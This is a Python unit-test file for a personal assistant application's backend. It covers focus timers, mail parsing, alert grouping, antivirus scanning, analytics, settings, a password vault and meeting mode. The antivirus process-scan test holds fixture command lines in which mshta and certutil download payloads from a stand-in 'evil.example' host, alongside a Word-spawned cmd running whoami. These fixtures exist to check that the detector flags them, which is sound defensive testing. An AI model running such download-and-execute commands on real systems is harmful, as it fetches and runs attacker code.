"""Phase 3/4 Core Backend Hardening tests covering Focus, Mail/Hub, Oversight, AV/Shields, Analytics, Settings, Vault & Meeting Mode."""

import os as _os
import sys as _sys

_sys.path.insert(0, _os.path.dirname(_os.path.abspath(__file__)))
import _isolation  # noqa: E402,F401

import ast  # noqa: E402
import os  # noqa: E402
import sys  # noqa: E402
import tempfile  # noqa: E402
import time  # noqa: E402
import unittest  # noqa: E402
from pathlib import Path  # noqa: E402
from types import SimpleNamespace  # noqa: E402
from unittest import mock  # noqa: E402

ROOT = Path(__file__).resolve().parent.parent
sys.path.insert(0, str(ROOT / "app"))

import analytics_mod  # noqa: E402
import antivirus  # noqa: E402
import config  # noqa: E402
import db  # noqa: E402
import focus  # noqa: E402
import gcal  # noqa: E402
import integrations_hub  # noqa: E402
import mail as mailmod  # noqa: E402
import oversight  # noqa: E402
import routes_settings  # noqa: E402
import settings_schema  # noqa: E402
import shield_monitors  # noqa: E402
import tools  # noqa: E402
import vault  # noqa: E402
import webscan  # noqa: E402
from core import meeting_mode, productivity  # noqa: E402


T0 = 1_850_000_000.0


class TestFocusUpgrades(unittest.TestCase):
    def setUp(self):
        with db.connect() as conn:
            conn.execute("DELETE FROM focus_sessions")
        focus.pop_deferred()
        self.addCleanup(self._cleanup)

    def _cleanup(self):
        focus.stop()
        focus.pop_deferred()
        with db.connect() as conn:
            conn.execute("DELETE FROM focus_sessions")

    def test_pause_resume_extend_pomodoro_distractions_and_deferred(self):
        sess = focus.start(
            25,
            "Deep work",
            now=T0,
            mode="pomodoro",
            work_minutes=25,
            break_minutes=5,
            cycle=2,
            phase="work",
        )
        self.assertEqual(sess["mode"], "pomodoro")
        self.assertEqual(sess["cycle"], 2)
        self.assertEqual(sess["phase"], "work")

        # Pause 5 minutes in -> 20 minutes (1200s) remaining
        paused = focus.pause(now=T0 + 300)
        self.assertIsNotNone(paused)
        self.assertTrue(paused["paused"])
        self.assertEqual(paused["pauseRemainingSec"], 1200)

        # Advancing clock past original end while paused must NOT expire the session
        st_paused = focus.status(now=T0 + 3000)
        self.assertTrue(st_paused["active"])
        self.assertTrue(st_paused["paused"])
        self.assertEqual(st_paused["pauseRemainingSec"], 1200)
        self.assertEqual(st_paused["remainingSec"], 1200)

        # Resume at T0 + 3000 -> endsAt shifts to T0 + 3000 + 1200
        resumed = focus.resume(now=T0 + 3000)
        self.assertFalse(resumed["paused"])
        self.assertEqual(round(resumed["endsAt"]), round(T0 + 4200))

        # Extend by 10 minutes
        extended = focus.extend(10, now=T0 + 3000)
        self.assertEqual(extended["minutes"], 35)
        self.assertEqual(round(extended["endsAt"]), round(T0 + 4800))

        # Distractions & deferred alerts
        d1 = focus.record_distraction("discord.exe")
        self.assertEqual(d1["distractionsCount"], 1)
        focus.defer_alert("email", "New email", "From Alice")
        focus.defer_alert("system", "Update", "Ready")

        st = focus.status(now=T0 + 3000)
        for key in (
            "active", "paused", "pauseRemainingSec", "remainingSec", "minutes",
            "label", "endsAt", "startedAt", "todayMinutes", "todaySessions",
            "cycle", "phase", "mode", "distractionsCount", "deferredCount", "serverTime",
        ):
            self.assertIn(key, st)
        self.assertEqual((st["distractionsCount"], st["deferredCount"], st["cycle"], st["mode"], st["phase"]),
                         (1, 2, 2, "pomodoro", "work"))

        popped = focus.pop_deferred()
        self.assertEqual(len(popped), 2)
        self.assertEqual(focus.status(now=T0 + 3000)["deferredCount"], 0)

    def test_focus_routes_and_tool_schema(self):
        # Inactive pause/resume/extend return 400
        self.assertEqual(focus.POST_ROUTES["/api/focus/pause"]({})[1], 400)
        self.assertEqual(focus.POST_ROUTES["/api/focus/resume"]({})[1], 400)
        self.assertEqual(focus.POST_ROUTES["/api/focus/extend"]({"minutes": 5})[1], 400)

        p_start, code = focus.POST_ROUTES["/api/focus/start"]({"mode": "pomodoro", "label": "Spec"})
        self.assertEqual(code, 200)
        self.assertTrue(p_start["active"])
        self.assertEqual(p_start["mode"], "pomodoro")

        p_pause, code = focus.POST_ROUTES["/api/focus/pause"]({})
        self.assertEqual((code, p_pause["paused"]), (200, True))
        p_ext, code = focus.POST_ROUTES["/api/focus/extend"]({"minutes": 5})
        self.assertEqual((code, p_ext["minutes"]), (200, 30))
        p_res, code = focus.POST_ROUTES["/api/focus/resume"]({})
        self.assertEqual((code, p_res["paused"]), (200, False))

        tool_def = next(t for t in tools.TOOLS_SCHEMA if t["function"]["name"] == "manage_focus")
        props = tool_def["function"]["parameters"]["properties"]
        self.assertEqual(props["action"]["enum"], ["start", "stop", "pause", "resume", "extend", "status"])
        self.assertIn("label", props)
        self.assertIn("minutes", props)


class TestMailAndIntegrationsHub(unittest.TestCase):
    def test_check_inbox_uid_bulk_vip_ordering_and_speech(self):
        raw_promo = (
            b"From: Deals <promo@shop.example>\r\n"
            b"Subject: URGENT invoice flash sale\r\n"
            b"Date: Thu, 03 Dec 2026 10:00:00 +0000\r\n"
            b"Message-ID: <promo-1@shop.example>\r\n"
            b"List-Unsubscribe: <mailto:unsub@shop.example>\r\n\r\n"
        )
        raw_vip_bulk = (
            b"From: CEO <ceo@acme.example>\r\n"
            b"Subject: Weekly company update\r\n"
            b"Date: Thu, 03 Dec 2026 12:00:00 +0000\r\n"
            b"Message-ID: <ceo-2@acme.example>\r\n"
            b"Precedence: bulk\r\n\r\n"
        )
        raw_auto = (
            b"From: Bot <noreply@ci.example>\r\n"
            b"Subject: Security alert build\r\n"
            b"Date: Thu, 03 Dec 2026 11:00:00 +0000\r\n"
            b"Message-ID: <auto-3@ci.example>\r\n"
            b"Auto-Submitted: auto-generated\r\n\r\n"
        )
        fake_imap = mock.MagicMock()
        fake_imap.search.return_value = ("OK", [b"1 2 3"])

        def _fetch(eid, _parts):
            mapping = {
                b"1": ("OK", [(b"1 (UID 101 RFC822.HEADER {10}", raw_promo)]),
                b"2": ("OK", [(b"2 (UID 102 RFC822.HEADER {10}", raw_vip_bulk)]),
                b"3": ("OK", [(b"3 (UID 103 RFC822.HEADER {10}", raw_auto)]),
            }
            return mapping[eid]

        fake_imap.fetch.side_effect = _fetch
        with mock.patch.object(mailmod, "_connect", return_value=fake_imap), \
                mock.patch.object(config, "EMAIL_VIP_SENDERS", ["ceo@acme.example"], create=True):
            res = mailmod.check_inbox(limit=10, only_unread=True)

        self.assertTrue(res["ok"])
        self.assertEqual(res["count"], 3)
        # Ordered newest-first by Date: 12:00 (ceo-2) -> 11:00 (auto-3) -> 10:00 (promo-1)
        self.assertEqual([e["uid"] for e in res["emails"]], ["102", "103", "101"])
        self.assertEqual(
            [e["messageId"] for e in res["emails"]],
            ["<ceo-2@acme.example>", "<auto-3@ci.example>", "<promo-1@shop.example>"],
        )
        by_uid = {e["uid"]: e for e in res["emails"]}
        self.assertTrue(by_uid["101"]["isBulk"])
        self.assertFalse(by_uid["101"]["important"])  # bulk suppresses keyword importance
        self.assertTrue(by_uid["103"]["isBulk"])
        self.assertFalse(by_uid["103"]["important"])  # Auto-Submitted suppresses keyword importance
        self.assertTrue(by_uid["102"]["isBulk"])
        self.assertTrue(by_uid["102"]["important"])   # VIP overrides bulk suppression

        # Speech interpolation with empty vs non-empty OWNER_TITLE
        with mock.patch.object(mailmod, "check_inbox", return_value={"ok": True, "emails": [], "count": 0}):
            with mock.patch.object(config, "OWNER_TITLE", "", create=True):
                s_empty = mailmod.summary_for_speech()
                self.assertEqual(s_empty, "No unread mail.")
            with mock.patch.object(config, "OWNER_TITLE", "Chief", create=True):
                s_title = mailmod.summary_for_speech()
                self.assertEqual(s_title, "No unread mail, Chief.")

    def test_mail_test_connection_and_hub_oauth_alias(self):
        fake_imap = mock.MagicMock()
        fake_imap.search.return_value = ("OK", [b"10 11"])
        fake_smtp = mock.MagicMock()
        fake_smtp.__enter__.return_value = fake_smtp
        with mock.patch.object(config, "EMAIL_ADDRESS", "u@example.com", create=True), \
                mock.patch.object(config, "EMAIL_APP_PASSWORD", "app-pw", create=True), \
                mock.patch.object(config, "SMTP_SERVER", "smtp.example.com", create=True), \
                mock.patch.object(config, "SMTP_PORT", 587, create=True), \
                mock.patch.object(mailmod, "_connect", return_value=fake_imap), \
                mock.patch.object(mailmod.smtplib, "SMTP", return_value=fake_smtp):
            res = mailmod.test_connection(include_smtp=True)
        self.assertTrue(res["ok"])
        self.assertTrue(res["imap"])
        self.assertTrue(res["smtp"])
        self.assertEqual(res["unread"], 2)

        # IMAP gmail_summary_payload reflects ok=True, connected=True
        with mock.patch.object(mailmod, "is_configured", return_value=True), \
                mock.patch.object(gcal, "has_google_token", return_value=False), \
                mock.patch.object(mailmod, "check_inbox", return_value={"ok": True, "emails": [{"uid": "1", "subject": "Hi", "from": "a@b.c"}], "count": 1}):
            p_imap = integrations_hub.gmail_summary_payload()
        self.assertTrue((p_imap["ok"] and p_imap["connected"]))
        self.assertEqual(p_imap["mode"], "imap_smtp")
        self.assertEqual(len(p_imap["messages"]), 1)

        # OAuth-only fallback
        oauth_msgs = [{"from": "boss@co.com", "subject": "Urgent", "date": "2026-12-03", "important": True}]
        with mock.patch.object(mailmod, "is_configured", return_value=False), \
                mock.patch.object(gcal, "has_google_token", return_value=True), \
                mock.patch.object(gcal, "gmail_important_unread", return_value={"emails": oauth_msgs, "count": 1}):
            p_oauth = integrations_hub.gmail_summary_payload()
        self.assertTrue(p_oauth["ok"])
        self.assertTrue(p_oauth["connected"])
        self.assertEqual(p_oauth["mode"], "oauth_readonly")
        self.assertEqual(p_oauth["messages"], oauth_msgs)

        # 'email' alias resolves to 'gmail'
        with mock.patch.object(integrations_hub, "gmail_summary_payload", return_value={"ok": True, "connected": True, "messages": []}):
            t_res = integrations_hub.test_integration("email")
        self.assertTrue(t_res["connected"])
        tog = integrations_hub.toggle_integration("email", False)
        self.assertEqual(tog["id"], "gmail")
        self.assertFalse(tog["enabled"])
        with mock.patch("routes_settings.save_settings") as save_mock:
            disc = integrations_hub.disconnect_integration("email")
        self.assertEqual(disc["id"], "gmail")
        save_mock.assert_called_once()


class TestOversightGrouping(unittest.TestCase):
    def setUp(self):
        oversight.clear_alerts()

    def tearDown(self):
        oversight.clear_alerts()

    def test_logical_group_mapping_and_exact_match(self):
        oversight.record_alert("shield_download", "Suspicious exe", "warning")
        oversight.record_alert("site-down", "example.com down", "critical")
        oversight.record_alert("battery", "Low battery", "warning")
        oversight.record_alert("focus", "Focus done", "info")
        oversight.record_alert("gmail", "2 unread", "info")

        sec_kinds = {a["kind"] for a in oversight.recent_alerts(kind="security")}
        self.assertEqual(sec_kinds, {"shield_download", "site-down"})

        sys_kinds = {a["kind"] for a in oversight.recent_alerts(kind="system")}
        self.assertEqual(sys_kinds, {"battery", "focus"})

        email_kinds = {a["kind"] for a in oversight.recent_alerts(kind="email")}
        self.assertEqual(email_kinds, {"gmail"})

        exact_kinds = {a["kind"] for a in oversight.recent_alerts(kind="shield_download")}
        self.assertEqual(exact_kinds, {"shield_download"})


class TestAntivirusAndShields(unittest.TestCase):
    def test_scan_quick_per_dir_budget_macros_and_defender_exit(self):
        self.assertTrue({".docm", ".xlsm", ".pptm", ".dotm"}.issubset(antivirus.MACRO_EXTENSIONS))
        home_dir = tempfile.mkdtemp()
        dl_dir = os.path.join(home_dir, "Downloads")
        tmp_dir = tempfile.mkdtemp()
        app_data = tempfile.mkdtemp()
        startup_dir = os.path.join(app_data, "Microsoft", "Windows", "Start Menu", "Programs", "Startup")
        os.makedirs(dl_dir, exist_ok=True)
        os.makedirs(startup_dir, exist_ok=True)

        # Populate Downloads with > 120 executables so a global cap would starve Temp & Startup
        for i in range(130):
            with open(os.path.join(dl_dir, f"f_{i}.ps1"), "w", encoding="utf-8") as fh:
                fh.write("Write-Host 'ok'")
        with open(os.path.join(tmp_dir, "dropper.docm"), "w", encoding="utf-8") as fh:
            fh.write("Auto_Open")
        with open(os.path.join(startup_dir, "boot.bat"), "w", encoding="utf-8") as fh:
            fh.write("echo ok")

        fake_proc = mock.Mock(returncode=2, stdout="Threat : Virus:DOS/Test_Quick\n", stderr="")
        with mock.patch("os.path.expanduser", return_value=home_dir), \
                mock.patch.dict(os.environ, {"TEMP": tmp_dir, "APPDATA": app_data}), \
                mock.patch.object(antivirus, "scan_processes", return_value={"ok": True, "suspicious": []}), \
                mock.patch.object(antivirus, "_find_mpcmdrun", return_value="MpCmdRun.exe"), \
                mock.patch.object(antivirus.subprocess, "run", return_value=fake_proc):
            res = antivirus.scan_quick()

        self.assertTrue(res["ok"])
        self.assertTrue(res["limit_reached"])
        self.assertEqual(res["scanned_per_dir"][dl_dir], 120)
        self.assertEqual(res["scanned_per_dir"][tmp_dir], 1)
        self.assertEqual(res["scanned_per_dir"][startup_dir], 1)
        self.assertEqual(res["defender_scan"]["exit_code"], 2)
        self.assertTrue(res["defender_scan"]["detected"])
        self.assertEqual(res["defender_scan"]["threat_name"], "Virus:DOS/Test_Quick")
        self.assertFalse(res["clean"])

    def test_scan_processes_parentage_and_lolbins(self):
        fake_procs = [
            SimpleNamespace(info={"pid": 100, "ppid": 1, "name": "WINWORD.EXE", "exe": "C:\\Program Files\\WINWORD.EXE", "cmdline": ["winword.exe"], "cpu_percent": 0.1}),
            SimpleNamespace(info={"pid": 101, "ppid": 100, "name": "cmd.exe", "exe": "C:\\Windows\\System32\\cmd.exe", "cmdline": ["cmd.exe", "/c", "whoami"], "cpu_percent": 0.1}),
            SimpleNamespace(info={"pid": 102, "ppid": 1, "name": "mshta.exe", "exe": "C:\\Windows\\System32\\mshta.exe", "cmdline": ["mshta.exe", "https://evil.example/a.hta"], "cpu_percent": 0.2}),
            SimpleNamespace(info={"pid": 103, "ppid": 1, "name": "certutil.exe", "exe": "C:\\Windows\\System32\\certutil.exe", "cmdline": ["certutil.exe", "-urlcache", "-f", "https://evil.example/p.exe"], "cpu_percent": 0.2}),
        ]
        with mock.patch.object(antivirus.psutil, "process_iter", return_value=fake_procs):
            res = antivirus.scan_processes()
        self.assertTrue(res["ok"])
        flagged_names = {p["name"].lower() for p in res["suspicious"]}
        self.assertTrue({"cmd.exe", "mshta.exe", "certutil.exe"}.issubset(flagged_names))

    def test_shield_monitors_subdirs_unchecked_linkguard_and_alert_prefs(self):
        # Subdirectory scanning + unchecked handling
        dl_root = tempfile.mkdtemp()
        sub = os.path.join(dl_root, "nested")
        os.makedirs(sub, exist_ok=True)
        watcher = shield_monitors.DownloadWatcher(folder=dl_root, settle_seconds=0)
        watcher.poll()

        exe_path = os.path.join(sub, "installer.exe")
        txt_path = os.path.join(sub, "readme.txt")
        with open(exe_path, "w", encoding="utf-8") as f:
            f.write("exe")
        with open(txt_path, "w", encoding="utf-8") as f:
            f.write("txt")

        with mock.patch.object(antivirus, "scan_file", return_value={"ok": True, "clean": False, "verdict": "unchecked", "scan_status": "scanned"}), \
                mock.patch.object(shield_monitors, "_alert") as alert_mock:
            watcher.poll()
        # Unchecked executable warns; unchecked .txt stays quiet
        self.assertEqual(alert_mock.call_count, 1)
        self.assertIn("installer.exe", alert_mock.call_args.args[1])

        # LinkGuard wired through webscan.check_link_safety
        guard = shield_monitors.LinkGuard()
        with mock.patch.object(webscan, "check_link_safety", return_value={
            "ok": True,
            "risk": "unsafe",
            "findings": [{"severity": "HIGH", "title": "Punycode lookalike domain", "detail": "xn--"}],
        }) as cls_mock, mock.patch.object(shield_monitors, "_alert") as alert_mock:
            guard.check("https://example-check.test/login")
        cls_mock.assert_called_once_with("https://example-check.test/login")
        self.assertTrue(alert_mock.called)

        # _alert respects NOTIFY_SECURITY_SOUND and NOTIFY_SECURITY_SPEAK
        fake_srv = SimpleNamespace(speak=mock.Mock())
        with mock.patch.dict(sys.modules, {"server": fake_srv}), \
                mock.patch("notify.notify_desktop") as notify_mock, \
                mock.patch.object(config, "NOTIFY_SECURITY_SOUND", False, create=True), \
                mock.patch.object(config, "NOTIFY_SECURITY_SPEAK", False, create=True):
            shield_monitors._alert("shield_link", "Muted security note", "warning")
        notify_mock.assert_not_called()
        fake_srv.speak.assert_not_called()

        with mock.patch.dict(sys.modules, {"server": fake_srv}), \
                mock.patch("notify.notify_desktop") as notify_mock, \
                mock.patch.object(config, "NOTIFY_SECURITY_SOUND", True, create=True), \
                mock.patch.object(config, "NOTIFY_SECURITY_SPEAK", True, create=True):
            shield_monitors._alert("shield_link", "Active security note", "warning")
        notify_mock.assert_called_once()
        fake_srv.speak.assert_called_once()


class TestAnalyticsAndSettings(unittest.TestCase):
    def setUp(self):
        with db.connect() as conn:
            conn.execute("DELETE FROM analytics_events")
            conn.execute("DELETE FROM focus_sessions")

    def tearDown(self):
        with db.connect() as conn:
            conn.execute("DELETE FROM analytics_events")
            conn.execute("DELETE FROM focus_sessions")

    def test_analytics_summary_focus_screentime_and_voice_telemetry(self):
        now = time.time()
        focus.start(20, "Done", now=now - 1500)
        focus.pop_finished(now=now - 100)
        focus.start(30, "Stopped", now=now - 60)
        focus.stop(now=now - 10)

        self.assertTrue(analytics_mod.record_event("voice_stt", "google", detail={"lang": "en-IN"}))
        self.assertTrue(analytics_mod.record_event("voice_stt", "groq", detail="ok"))
        self.assertTrue(analytics_mod.record_event("voice_tts", "edge", detail="ok", numeric_value=240))
        self.assertTrue(analytics_mod.record_event("voice_tts", "edge", detail="ok", numeric_value=360))

        with mock.patch.object(productivity, "tracking_status", return_value={"enabled": False, "active": False}), \
                mock.patch.object(productivity, "week", return_value={"days": [], "total": 0, "topApps": []}):
            s = analytics_mod.summary("7d")

        self.assertTrue(s["ok"])
        self.assertIn("screenTime", s)
        self.assertEqual(s["screenTime"]["status"]["enabled"], False)
        self.assertEqual(s["productivity"]["todaySessions"], 2)
        self.assertEqual(s["productivity"]["completedSessions"], 1)
        self.assertEqual(s["productivity"]["stoppedSessions"], 1)
        self.assertEqual(s["productivity"]["completionRate"], 50.0)
        self.assertTrue(len(s["productivity"]["dailyFocusSeries"]) >= 1)
        self.assertEqual(s["voice"]["turns"], 2)
        self.assertEqual(s["voice"]["sttProviderCounts"], {"google": 1, "groq": 1})
        self.assertEqual(s["voice"]["ttsProviderCounts"], {"edge": 2})
        self.assertEqual(s["voice"]["avgTtsLatencyMs"], 300)

    def test_new_settings_keys_present_in_schema_routes_and_configs(self):
        expected_keys = {
            "SCREEN_TIME_ENABLED", "MUSIC_HISTORY_ENABLED",
            "NOTIFY_EMAIL_SOUND", "NOTIFY_EMAIL_SPEAK",
            "NOTIFY_FOCUS_SOUND", "NOTIFY_FOCUS_SPEAK",
            "NOTIFY_WATCHDOG_SOUND", "NOTIFY_WATCHDOG_SPEAK",
            "EMAIL_VIP_SENDERS", "SMTP_SERVER", "SMTP_PORT",
            "FOCUS_DND_ENABLED", "FOCUS_DISTRACTION_APPS",
            "FOCUS_POMODORO_WORK_MINS", "FOCUS_POMODORO_BREAK_MINS",
        }
        self.assertTrue(expected_keys.issubset(set(settings_schema.SCHEMA.keys())))
        self.assertTrue(expected_keys.issubset(set(routes_settings.SHOWN_SETTINGS.keys())))
        self.assertTrue(expected_keys.issubset(set(config.ALLOWED_CONFIG_KEYS)))
        for k in expected_keys:
            self.assertTrue(hasattr(config, k), f"config missing {k}")

        example_src = (ROOT / "app" / "config.example.py").read_text(encoding="utf-8")
        tree = ast.parse(example_src)
        assigned = {
            node.targets[0].id
            for node in tree.body
            if isinstance(node, ast.Assign) and isinstance(node.targets[0], ast.Name)
        }
        self.assertTrue(expected_keys.issubset(assigned))
        for k in expected_keys:
            self.assertIn(f'"{k}"', example_src)


class TestVaultAndMeetingMode(unittest.TestCase):
    def test_vault_list_entries_masks_password(self):
        tmp_dir = tempfile.mkdtemp()
        vpath = os.path.join(tmp_dir, "vault.json")
        with mock.patch.object(vault, "VAULT_PATH", vpath), \
                mock.patch("secure_store.protect", side_effect=lambda s: f"ENC:{s}"), \
                mock.patch("secure_store.is_protected", side_effect=lambda s: s.startswith("ENC:")), \
                mock.patch("secure_store.unprotect", side_effect=lambda s: s[4:]):
            self.assertTrue(vault.save_entry("GitHub", "maher@example.com", "SuperSecret123!", "https://github.com"))
            entries = vault.list_entries()
        self.assertEqual(len(entries), 1)
        item = entries[0]
        self.assertEqual(item["label"], "GitHub")
        self.assertEqual(item["username"], "maher@example.com")
        self.assertEqual(item["url"], "https://github.com")
        self.assertTrue(item["updatedAt"])
        self.assertNotIn("password", item)
        self.assertNotIn("SuperSecret123!", str(entries))

    def test_meeting_mode_model_and_get_status(self):
        src = (ROOT / "app" / "core" / "meeting_mode.py").read_text(encoding="utf-8")
        self.assertNotIn("llama3-8b-8192", src)
        with mock.patch.object(config, "GROQ_MODEL", "llama-3.3-70b-versatile", create=True):
            st = meeting_mode.get_status()
        self.assertTrue(st["ok"])
        self.assertEqual(st["model"], "llama-3.3-70b-versatile")
        self.assertFalse(st["recording"])
        self.assertIn("audioPath", st)
        self.assertIn("configured", st)


if __name__ == "__main__":
    unittest.main()
